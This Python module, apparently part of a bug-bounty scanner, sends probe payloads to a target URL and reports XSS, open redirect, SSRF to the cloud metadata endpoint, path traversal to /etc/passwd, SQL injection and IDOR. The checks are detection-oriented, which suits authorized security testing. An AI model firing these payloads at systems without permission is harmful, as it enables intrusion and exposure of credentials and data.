from __future__ import annotations

import asyncio
import re
from typing import Any, Dict, List
from urllib.parse import parse_qsl, urlencode, urlparse, urlunparse

import httpx

from bb_core import get_logger

logger = get_logger(__name__)


def _merge_params(base_url: str, params: Dict[str, str]) -> str:
    parsed = urlparse(base_url)
    existing = dict(parse_qsl(parsed.query))
    existing.update(params)
    query = urlencode(existing, doseq=True)
    return urlunparse(parsed._replace(query=query))


async def check_xss(client: httpx.AsyncClient, base_url: str) -> List[Dict[str, Any]]:
    payload = "<script>alert(1337)</script>"
    url = _merge_params(base_url, {"bbxss": payload})
    resp = await client.get(url)
    if payload in resp.text:
        return [
            {
                "type": "xss",
                "url": str(resp.request.url),
                "evidence": "Payload reflected verbatim in response body",
            }
        ]
    return []


async def check_open_redirect(client: httpx.AsyncClient, base_url: str) -> List[Dict[str, Any]]:
    external = "https://example.org"
    url = _merge_params(base_url, {"next": external, "url": external})
    resp = await client.get(url, allow_redirects=False)
    location = resp.headers.get("location", "")
    if resp.is_redirect and location.startswith(external):
        return [
            {
                "type": "open_redirect",
                "url": str(resp.request.url),
                "evidence": f"Redirects directly to attacker-controlled destination ({location})",
            }
        ]
    return []


async def check_ssrf(client: httpx.AsyncClient, base_url: str) -> List[Dict[str, Any]]:
    payload_url = "http://169.254.169.254/latest/meta-data/"
    url = _merge_params(base_url, {"url": payload_url})
    resp = await client.get(url)
    indicators = ("ami-", "meta-data", "instance-id")
    if any(token in resp.text.lower() for token in indicators):
        return [
            {
                "type": "ssrf",
                "url": str(resp.request.url),
                "evidence": "Response appears to include metadata service content",
            }
        ]
    return []


async def check_lfi(client: httpx.AsyncClient, base_url: str) -> List[Dict[str, Any]]:
    payload = "../../../../etc/passwd"
    url = _merge_params(base_url, {"file": payload})
    resp = await client.get(url)
    if "root:x:" in resp.text:
        return [
            {
                "type": "lfi",
                "url": str(resp.request.url),
                "evidence": "Found /etc/passwd markers in the response",
            }
        ]
    return []


async def check_sqli(client: httpx.AsyncClient, base_url: str) -> List[Dict[str, Any]]:
    payload = "1' OR '1'='1"
    url = _merge_params(base_url, {"id": payload})
    resp = await client.get(url)
    error_patterns = (
        "sql syntax",
        "mysql",
        "unclosed quotation",
        "odbc",
        "psql",
    )
    lower = resp.text.lower()
    if any(pattern in lower for pattern in error_patterns):
        return [
            {
                "type": "sqli",
                "url": str(resp.request.url),
                "evidence": "SQL error pattern observed in response",
            }
        ]
    return []


async def check_idor(client: httpx.AsyncClient, base_url: str) -> List[Dict[str, Any]]:
    url_a = _merge_params(base_url, {"id": "1"})
    url_b = _merge_params(base_url, {"id": "2"})
    resp_a, resp_b = await asyncio.gather(client.get(url_a), client.get(url_b))
    if resp_a.status_code == 200 and resp_b.status_code == 200 and resp_a.text != resp_b.text:
        return [
            {
                "type": "idor",
                "url": f"{url_a} vs {url_b}",
                "evidence": "Different user objects returned for sequential IDs",
            }
        ]
    return []


async def run_vulnerability_checks(client: httpx.AsyncClient, base_url: str) -> List[Dict[str, Any]]:
    checks = [
        check_xss,
        check_open_redirect,
        check_ssrf,
        check_lfi,
        check_sqli,
        check_idor,
    ]
    findings: List[Dict[str, Any]] = []
    for check in checks:
        try:
            findings.extend(await check(client, base_url))
        except httpx.RequestError as exc:
            logger.debug("%s failed: %s", check.__name__, exc)
        except Exception as exc:  # pragma: no cover - defensive
            logger.exception("Unexpected failure in %s", check.__name__)
    return findings
